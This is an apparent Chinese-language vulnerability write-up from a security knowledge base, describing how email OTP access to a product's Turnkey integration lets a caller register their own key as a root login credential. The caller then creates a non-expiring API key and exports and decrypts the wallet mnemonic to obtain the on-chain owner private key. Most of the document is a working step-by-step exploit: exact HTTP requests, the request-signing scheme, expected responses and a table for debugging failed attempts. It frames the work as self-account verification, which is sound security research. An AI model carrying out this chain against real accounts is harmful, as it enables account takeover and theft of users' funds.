# Turnkey 子组织：邮箱 OTP → 自持 P-256 注册为 LOGIN 凭据 → 永久 API Key → 导出钱包助记词

> 全部验证均在**自建测试账号**（自控一次性邮箱）上完成，未触碰任何第三方账号。
> 文中 org/user/wallet id、邮箱、助记词、私钥均已脱敏或用占位符；实证产物见任务目录（tk_verify_out.json / tk_impact_out.json / export_bundle*.json / decrypt_export.js）。

## 0. 结论与危害

产品业务接口 `/api/turnkey/check-otp-new/{accountId}` 允许调用方**把自己生成的 P-256 公钥注册为该账号 Turnkey 子组织的 `CREDENTIAL_TYPE_LOGIN` 凭据**，且该子组织：

- `rootQuorum = { threshold: 1, users: [<rootUserId>] }` —— 单用户即达 quorum
- `policies = []` —— 无任何策略限制
- `features = [EMAIL_RECOVERY, OTP_EMAIL_AUTH]`

因此「控制账号邮箱（能收 OTP）」= 「取得该 Turnkey 子组织的 root 级只写/读取凭据」：

1. 换取 900s READ_WRITE 会话；
2. 用会话创建**无过期** API Key（持久化，会话过期后仍可用）；
3. 用 API Key `export_wallet` 导出默认钱包助记词（HPKE 加密到攻击者公钥），本地解密 + BIP32 派生 = 该账号链上 `userSafe` 的 **owner 私钥**。

即：邮箱 OTP 单点被控 → 绕过 Turnkey 托管 → 直接支配该账号链上资金钱包。

## 1. 前置条件

- 一个自己控制的账号邮箱（一次性邮箱即可，注册/建号流程见 kb#520 / kb#524），能读到业务系统发出的 Turnkey OTP。
- 会话：`Cookie: session_<userId>=...` 且请求头带 `X-Active-User: <userId>`（部分部署还需 `X-Account-Id`、`X-Client-Platform: web`）。
- 本地具备：P-256 密钥生成 + SHA256-ECDSA（DER hex）；HPKE(base, DHKEM P-256 / HKDF-SHA256 / AES-256-GCM) 解密；BIP39/BIP32 派生。Node 20 + `@turnkey/crypto`/`ethers` 即可。
- 目标 Turnkey 侧：`api.turnkey.com`；`organizationId` 从业务接口返回或 `get_organization` 取。

## 2. 生成自持密钥并换取会话

```http
POST https://<cash-api-host>/api/turnkey/send-email-otp-new/{accountId}
Cookie: session_<userId>=...        X-Active-User: <userId>
→ 收信拿 otpId / otpCode
```

```http
POST https://<cash-api-host>/api/turnkey/check-otp-new/{accountId}
Content-Type: application/json
Cookie: session_<userId>=...        X-Active-User: <userId>

{"otpId":"<otpId>","otpCode":"<code>","targetPublicKey":"04<64字节 X||Y>"}
```

成功：

```json
200 {"data":{"session":"eyJhbGciOiJFUzI1NiJ9....SESSION_TYPE_READ_WRITE...."}}
```

- `targetPublicKey` 用**未压缩** 130-hex（`04`+X+Y）；服务端会把它登记为该子组织的 LOGIN 凭据。
- 该 session JWT 为 900s，`SESSION_TYPE_READ_WRITE`。

> 关键点：这个接口没有任何「用户确认新增登录凭据」的二次校验——持有邮箱 OTP 的调用方即可往账号的托管组织里塞自己的钥匙。

## 3. X-Stamp 认证格式（Turnkey public API）

所有请求都是 `POST https://api.turnkey.com/public/v1/{query,submit}/<method>`，头部：

```
X-Stamp: base64url(JSON{
  "publicKey": "<与注册时完全一致的公钥 hex>",
  "scheme": "SIGNATURE_SCHEME_TK_API_P256",
  "signature": "<对『最终发送的原始 body 字节』做 SHA256-ECDSA-P256 的 DER hex>"
})
```

要点/坑：

- 签名对象是**原始 body 字节**：先 `JSON.stringify(obj)` 得到字符串，签它，再把同一串作为 body 发送（不要重排、不要加空格）。
- 每次请求 body 必须含 `organizationId`（查询类也一样）。
- publicKey 编码必须与注册时一致：注册用 130-hex 未压缩就用未压缩签名；注册用 66-hex 压缩就用压缩签名。不一致 → `401 PUBLIC_KEY_NOT_FOUND`（已实测两种形式对照）。

身份确认：

```json
POST /public/v1/query/whoami
{"organizationId":"<orgId>"}
→ 200 {"organizationId":"<orgId>","userId":"<rootUserId>","username":"Root User"}
```

读到 `username: Root User` 即说明拿到的就是 root 级凭据。

## 4. 创建无过期 API Key（持久化）

```json
POST /public/v1/submit/create_api_keys        (X-Stamp，用第 2 步的 LOGIN 公钥)
{
  "organizationId":"<orgId>",
  "timestampMs":"<Date.now()>",
  "type":"ACTIVITY_TYPE_CREATE_API_KEYS_V2",
  "parameters":{
    "userId":"<rootUserId>",
    "apiKeys":[{
      "apiKeyName":"ops-<rand>",
      "publicKey":"03<32字节 x>",          // 自己新生成的一对 P-256 的压缩公钥
      "curveType":"API_KEY_CURVE_P256"
    }]
  }
}
```

成功：

```json
200 {"activity":{"status":"ACTIVITY_STATUS_COMPLETED","result":{"createApiKeysResult":{"apiKeyIds":["<keyId>"]}}}}
```

- **不要**填 `expirationSeconds` → 生成的是无过期凭据（`CREDENTIAL_TYPE_API_KEY_P256`）。
- 之后所有请求改用这枚新钥签名（publicKey 用压缩 66-hex），与登录会话完全解耦。

持久化验证（判据）：等第 2 步 session 的 `exp` 过去后，再用新钥 `whoami` → 仍 200，即凭据独立存活。

## 5. 导出默认钱包助记词

```json
POST /public/v1/submit/export_wallet          (X-Stamp，用新 API Key)
{
  "organizationId":"<orgId>",
  "timestampMs":"<Date.now()>",
  "type":"ACTIVITY_TYPE_EXPORT_WALLET",
  "parameters":{
    "walletId":"<walletId>",                       // 由 list_wallets / get_organization 取
    "targetPublicKey":"04<65字节未压缩公钥>"        // 自己新生成（或复用）的加密目标公钥
  }
}
```

成功：

```json
200 {"activity":{"status":"ACTIVITY_STATUS_COMPLETED","result":{"exportWalletResult":
  {"walletId":"<walletId>","exportBundle":"{\"version\":\"v1.0.0\",\"data\":\"7b22...\",\"dataSignature\":...}"}}}}
```

本地解密（HPKE base mode，DHKEM(P-256, HKDF-SHA256) + HKDF-SHA256 + AES-256-GCM；`aad = encappedPublic||receiverPublic`，`labeledIkm/labeledInfo` 按 `@turnkey/crypto` 实现）→ 得到 BIP39 助记词。

```js
// 骨架（完整实现见 @turnkey/crypto 的 hpkeDecrypt / 任务产物 decrypt_export.js）
const mnemonic = hpkeDecrypt(bundleObj, receiverPrivateKeyP256);  // "<12 词，已脱敏>"
```

派生并核对：

```
BIP39 seed → BIP32 m/44'/60'/0'/0/0 → address
= get_wallet_account(path "m/44'/60'/0'/0/0").address
= 该 org 的 turnkeyAddress
= 该账号链上 userSafe 的 owner
```

本次实测：派生地址与 `get_wallet_account` / org `turnkeyAddress` 完全一致；导出后 `list_wallets` 显示 `exported:true`。

## 6. 判据汇总（缺一不算成立）

1. `whoami` 200 且 `username:"Root User"`（凭据为该子组织 root）。
2. `get_organization` 返回 `policies: []`、`rootQuorum.threshold = 1`（无策略/单签，托管形同虚设）。
3. `create_api_keys` 返回 `ACTIVITY_STATUS_COMPLETED` 且 `apiKeyIds` 非空。
4. **会话过期之后**新 API Key 仍 `whoami` 200（持久化，不是 900s 临时态）。
5. `export_wallet` 返回 COMPLETED，本地解密得助记词，且派生地址 == userSafe owner（闭环到链上资金）。

## 7. 常见失败原因 / 阴性对照

| 现象 | 原因 |
|---|---|
| `401 PUBLIC_KEY_NOT_FOUND` | X-Stamp 中 publicKey 编码与注册时不一致（压缩/未压缩混用） |
| `400` 或签名不匹配 | 签名对象不是逐字节等于发送的 body（重排/缩进/多余空格） |
| `400` | 查询请求漏了 `organizationId` |
| `401 PUBLIC_KEY_NOT_FOUND`（跨 org） | 同一凭据打别的 organizationId —— 这是本账号内部能力，非通用越权（本次已实测对照） |
| `403 does not belong` | 用 A org 凭据取 B org 的 activity，属正常边界 |
| `activity.status != COMPLETED` | 策略/权限不足或参数错，不要当成成功 |

## 8. 与 kb#537 的关系

- kb#537 从「已持有某枚 P-256 API Key 私钥 d」起步，讲 X-Stamp 只读接管 + export/解密。
- **本条补的是上游关键一环**：在没有 API Key 的情况下，仅凭账号邮箱 OTP，就能把自持公钥注册成 LOGIN 凭据，并把临时会话升级为无过期 API Key。两条串起来即为「邮箱 → 链上资金 owner 私钥」的完整链。